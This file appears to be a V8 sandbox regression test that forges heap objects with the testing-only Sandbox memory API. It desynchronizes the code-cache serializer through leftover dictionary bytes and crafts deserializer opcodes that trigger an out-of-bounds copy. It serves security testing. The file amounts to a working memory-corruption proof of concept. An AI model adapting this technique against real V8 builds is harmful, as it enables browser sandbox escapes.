// Copyright 2026 the V8 project authors. All rights reserved.
// Use of this source code is governed by a BSD-style license that can be
// found in the LICENSE file.

// Flags: --sandbox-testing --cache=after-execute

function target() {}
target();

const kJSFunctionSfiOffset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdFor('JS_FUNCTION_TYPE'), 'shared_function_info');
const kSfiUntrustedFunctionDataOffset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdFor('SHARED_FUNCTION_INFO_TYPE'),
    'untrusted_function_data');
const kJSArrayElementsOffset = Sandbox.getFieldOffset(
    Sandbox.getInstanceTypeIdFor('JS_ARRAY_TYPE'), 'elements');
const kByteArrayType = Sandbox.getInstanceTypeIdFor('BYTE_ARRAY_TYPE');
const kByteArrayMapOffset = Sandbox.getFieldOffset(kByteArrayType, 'map');
const kByteArrayLengthOffset = Sandbox.getFieldOffset(kByteArrayType, 'length');
const kByteArrayValuesOffset = Sandbox.getFieldOffset(kByteArrayType, 'values');
const kSwissDictType =
    Sandbox.getInstanceTypeIdFor('SWISS_NAME_DICTIONARY_TYPE');
const kSwissDictMapOffset = Sandbox.getFieldOffset(kSwissDictType, 'map');
const kSwissDictHashOffset = Sandbox.getFieldOffset(kSwissDictType, 'hash');
const kSwissDictCapacityOffset =
    Sandbox.getFieldOffset(kSwissDictType, 'capacity');
const kSwissDictMetaTableOffset =
    Sandbox.getFieldOffset(kSwissDictType, 'meta_table');
const kMapType = Sandbox.getInstanceTypeIdFor('MAP_TYPE');
const kMapMapOffset = Sandbox.getFieldOffset(kMapType, 'map');
const kMapInstanceTypeOffset =
    Sandbox.getFieldOffset(kMapType, 'instance_type');
const kFixedArrayType = Sandbox.getInstanceTypeIdFor('FIXED_ARRAY_TYPE');
const kFixedArrayMapOffset = Sandbox.getFieldOffset(kFixedArrayType, 'map');
const kFixedArrayLengthOffset =
    Sandbox.getFieldOffset(kFixedArrayType, 'length');
const kFixedArrayObjectsOffset =
    Sandbox.getFieldOffset(kFixedArrayType, 'objects');

let memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
let target_addr = Sandbox.getAddressOf(target);
let sfi_addr =
    (memory.getUint32(target_addr + kJSFunctionSfiOffset, true) - 1) & 0xffffffff;

// Allocate carrier arrays
let carrier_dict1 = new Array(64);
let dict1_addr = (memory.getUint32(Sandbox.getAddressOf(carrier_dict1) + kJSArrayElementsOffset, true) - 1) & 0xffffffff;

let carrier_ba1 = new Array(64);
let ba1_addr = (memory.getUint32(Sandbox.getAddressOf(carrier_ba1) + kJSArrayElementsOffset, true) - 1) & 0xffffffff;

let carrier_ba2 = new Array(256);
let ba2_addr = (memory.getUint32(Sandbox.getAddressOf(carrier_ba2) + kJSArrayElementsOffset, true) - 1) & 0xffffffff;

let carrier_fa = new Array(256);
let fa_addr = (memory.getUint32(Sandbox.getAddressOf(carrier_fa) + kJSArrayElementsOffset, true) - 1) & 0xffffffff;

// Resolve read-only static maps dynamically rather than hardcoding addresses.
let fixed_array_map = memory.getUint32(fa_addr + kFixedArrayMapOffset, true);
let meta_map = memory.getUint32((fixed_array_map & ~1) + kMapMapOffset, true);
function findReadOnlyMap(instance_type) {
  for (let addr = 0; addr < 0x4000; addr += 4) {
    if (memory.getUint32(addr + kMapMapOffset, true) === meta_map &&
        memory.getUint16(addr + kMapInstanceTypeOffset, true) ===
            instance_type) {
      return (addr + 1) >>> 0;
    }
  }
  throw new Error('Could not find ReadOnlySpace map for type ' + instance_type);
}
let byte_array_map = findReadOnlyMap(kByteArrayType);
let swiss_map = findReadOnlyMap(kSwissDictType);

// Zero carrier buffers
for (let i = 0; i < 256; i += 4) memory.setUint32(dict1_addr + i, 0, true);
for (let i = 0; i < 256; i += 4) memory.setUint32(ba1_addr + i, 0, true);
for (let i = 0; i < 512; i += 4) memory.setUint32(ba2_addr + i, 0, true);
for (let i = 0; i < 512; i += 4) memory.setUint32(fa_addr + i, 0, true);

// Setup meta table ByteArray for dict1
memory.setUint32(ba1_addr + kByteArrayMapOffset, byte_array_map, true);
memory.setUint32(ba1_addr + kByteArrayLengthOffset, 16, true);

// Setup payload carrier ByteArray (ba2)
memory.setUint32(ba2_addr + kByteArrayMapOffset, byte_array_map, true);
memory.setUint32(ba2_addr + kByteArrayLengthOffset, 256, true);

// Format SwissNameDictionary (capacity = 1 -> unaligned SizeFor = 42 bytes -> 2 leftover bytes)
memory.setUint32(dict1_addr + kSwissDictMapOffset, swiss_map, true);
memory.setUint32(dict1_addr + kSwissDictHashOffset, 0, true);               // hash
memory.setUint32(dict1_addr + kSwissDictCapacityOffset, 1, true);               // capacity = 1
memory.setUint32(dict1_addr + kSwissDictMetaTableOffset, ba1_addr + 1, true);   // meta_table -> ba1

// Stream desynchronization via leftover bytes at dict1 offset 40, 41:
// Opcode 0x11 (kVariableRawData) consuming 3 tagged words (12 bytes)
// to skip the ByteArray serialization header of ba2.
memory.setUint8(dict1_addr + 40, 0x11);
memory.setUint8(dict1_addr + 41, 0x0c);                  // (3 << 2) | 0 = 12

// Construct synthetic deserializer byte stream inside ba2 payload:
let p = ba2_addr + kByteArrayValuesOffset;
memory.setUint8(p + 0, 0x00);                            // 12th skipped byte

// Bytecode: kOffHeapBackingStore (0x0d)
memory.setUint8(p + 1, 0x0d);
// byte_length: 65536 bytes (0x00010000)
// Deserializer allocates 64KB backing store and triggers unchecked memcpy
// beyond the end of the host heap snapshot buffer (CopyRaw).
memory.setUint32(p + 2, 65536, true);

// Format FixedArray linking dict1 and ba2
memory.setUint32(fa_addr + kFixedArrayMapOffset, fixed_array_map, true);
memory.setUint32(fa_addr + kFixedArrayLengthOffset, 91 << 1, true);            // length = Smi(91)
memory.setUint32(fa_addr + kFixedArrayObjectsOffset, dict1_addr + 1, true);     // elements[0] = dict1
memory.setUint32(fa_addr + kFixedArrayObjectsOffset + 4, ba2_addr + 1, true);      // elements[1] = ba2

// Attach corrupted FixedArray to target function SFI untrusted_function_data
memory.setUint32(sfi_addr + kSfiUntrustedFunctionDataOffset, fa_addr + 1, true);
